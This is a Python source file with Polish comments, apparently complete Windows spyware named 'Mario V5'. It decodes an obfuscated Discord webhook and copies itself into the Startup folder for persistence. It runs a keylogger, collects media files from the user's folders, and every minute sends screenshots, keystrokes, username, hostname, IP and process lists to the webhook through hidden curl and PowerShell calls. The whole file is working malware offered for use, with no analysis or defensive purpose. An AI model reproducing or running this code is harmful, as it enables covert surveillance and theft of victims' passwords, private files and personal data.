import os
import subprocess
import base64
import socket
import sys
import time
import shutil
import json
import glob
import urllib.request
from pynput.keyboard import Listener

# --- ZAKODOWANY WEBHOOK NIE ZAJEBIESZ CHUJU ---
_b1 = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5NzMyMzY5NzgxODcwMjAxNi8="
_b2 = "dGZBZTFTRXl2TGpycnRrZjNyQ1ZWVXowaGRESnRGbTU0elRCTml3SkNZWUgxNlRfNzJiS19DemFVc2dqX05QcWdJTk0="

log_buffer = ""

def _u():
    try: return base64.b64decode(_b1).decode() + base64.b64decode(_b2).decode()
    except: return None

def get_ip():
    """Pobiera publiczny adres IP."""
    try:
        return urllib.request.urlopen('https://api.ipify.org').read().decode('utf8')
    except:
        try:
            return socket.gethostbyname(socket.gethostname())
        except:
            return "Nieznane"

def on_press(key):
    global log_buffer
    k = str(key).replace("'", "")
    if k == "Key.space": log_buffer += " "
    elif k == "Key.enter": log_buffer += "\n[ENTER]\n"
    elif k == "Key.backspace": log_buffer += "[BACK]"
    elif "Key." in k: log_buffer += f"[{k.split('.')[1].upper()}]"
    else: log_buffer += k

def start_keylogger():
    Listener(on_press=on_press).start()

def set_persistence():
    try:
        if getattr(sys, 'frozen', False):
            p = sys.executable
            d = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup', os.path.basename(p))
            if not os.path.exists(d): shutil.copy(p, d)
    except: pass

def loot_media(url):
    """Przeszukuje foldery w poszukiwaniu multimediów i wysyła je na Webhook."""
    home = os.path.expanduser('~')
    # Rozszerzenia do kradzieży
    exts = ['*.mp3', '*.mp4', '*.jpg', '*.jpeg', '*.png', '*.mov', '*.avi']
    target_dirs = ['Desktop', 'Documents', 'Pictures', 'Videos']
    
    found_files = []
    for d in target_dirs:
        for ext in exts:
            found_files.extend(glob.glob(os.path.join(home, d, '**', ext), recursive=True))

    for file_path in found_files:
        try:
            # Limit Discorda dla zwykłych kont to ok 25MB (bezpieczniej 20MB)
            if os.path.getsize(file_path) < 20000000:
                name = os.path.basename(file_path)
                # Wysyłka przez curl.exe
                subprocess.run(f"curl.exe -F \"file=@{file_path}\" -F \"content=📁 Znalazłem plik: `{name}`\" {url}", 
                               shell=True, capture_output=True, creationflags=0x08000000)
                time.sleep(2) # Przerwa, żeby Discord nie zablokował Webhooka
        except: continue

def get_system_report(file_path):
    global log_buffer
    try:
        cmd = "Get-Process | Select-Object Name, Id, CPU | Out-String"
        procs = subprocess.check_output(["powershell", "-Command", cmd]).decode('utf-8', errors='ignore')
        with open(file_path, "w", encoding="utf-8") as f:
            f.write(f"--- RAPORT MARIO V5 ---\nIP: {get_ip()}\nKLAWIATURA:\n{log_buffer if log_buffer else 'Brak'}\n\nPROCESY:\n{procs}")
        log_buffer = ""
    except: pass

def send_payload(url, title, color, img_path, txt_path):
    ip_addr = get_ip()
    payload = {
        "embeds": [{
            "title": title, "color": color,
            "fields": [
                {"name": "👤 User", "value": f"`{os.getlogin()}`", "inline": True},
                {"name": "🖥️ Host", "value": f"`{socket.gethostname()}`", "inline": True},
                {"name": "🌐 IP Address", "value": f"`{ip_addr}`", "inline": False}
            ],
            "image": {"url": "attachment://screen.png"}
        }]
    }
    tmp_json = os.path.join(os.environ['TEMP'], "p.json")
    with open(tmp_json, "w", encoding="utf-8") as f: json.dump(payload, f)

    ps_cmd = (
        "Add-Type -AssemblyName System.Windows.Forms; "
        "$b = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height); "
        "$g = [System.Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0,0,0,0,$b.Size); $b.Save('" + img_path + "'); $g.Dispose(); $b.Dispose(); "
        "curl.exe -X POST '" + url + "' -F 'payload_json=<" + tmp_json + "' -F 'file1=@" + img_path + ";filename=screen.png' -F 'file2=@" + txt_path + "';"
    )
    subprocess.run(["powershell", "-Command", ps_cmd], capture_output=True, creationflags=0x08000000)
    for f in [tmp_json, img_path, txt_path]:
        if os.path.exists(f): os.remove(f)

def main():
    wh = _u()
    if not wh: return
    set_persistence()
    start_keylogger()
    
    # Raz na starcie kradniemy media (może zająć chwilę)
    import threading
    threading.Thread(target=loot_media, args=(wh,), daemon=True).start()
    
    while True:
        img = os.path.join(os.environ['TEMP'], "s.png")
        txt = os.path.join(os.environ['TEMP'], "l.txt")
        get_system_report(txt)
        send_payload(wh, "📸 Mario V5: Monitoring + Media Looter", 3066993, img, txt)
        time.sleep(60)

if __name__ == "__main__":
    main()
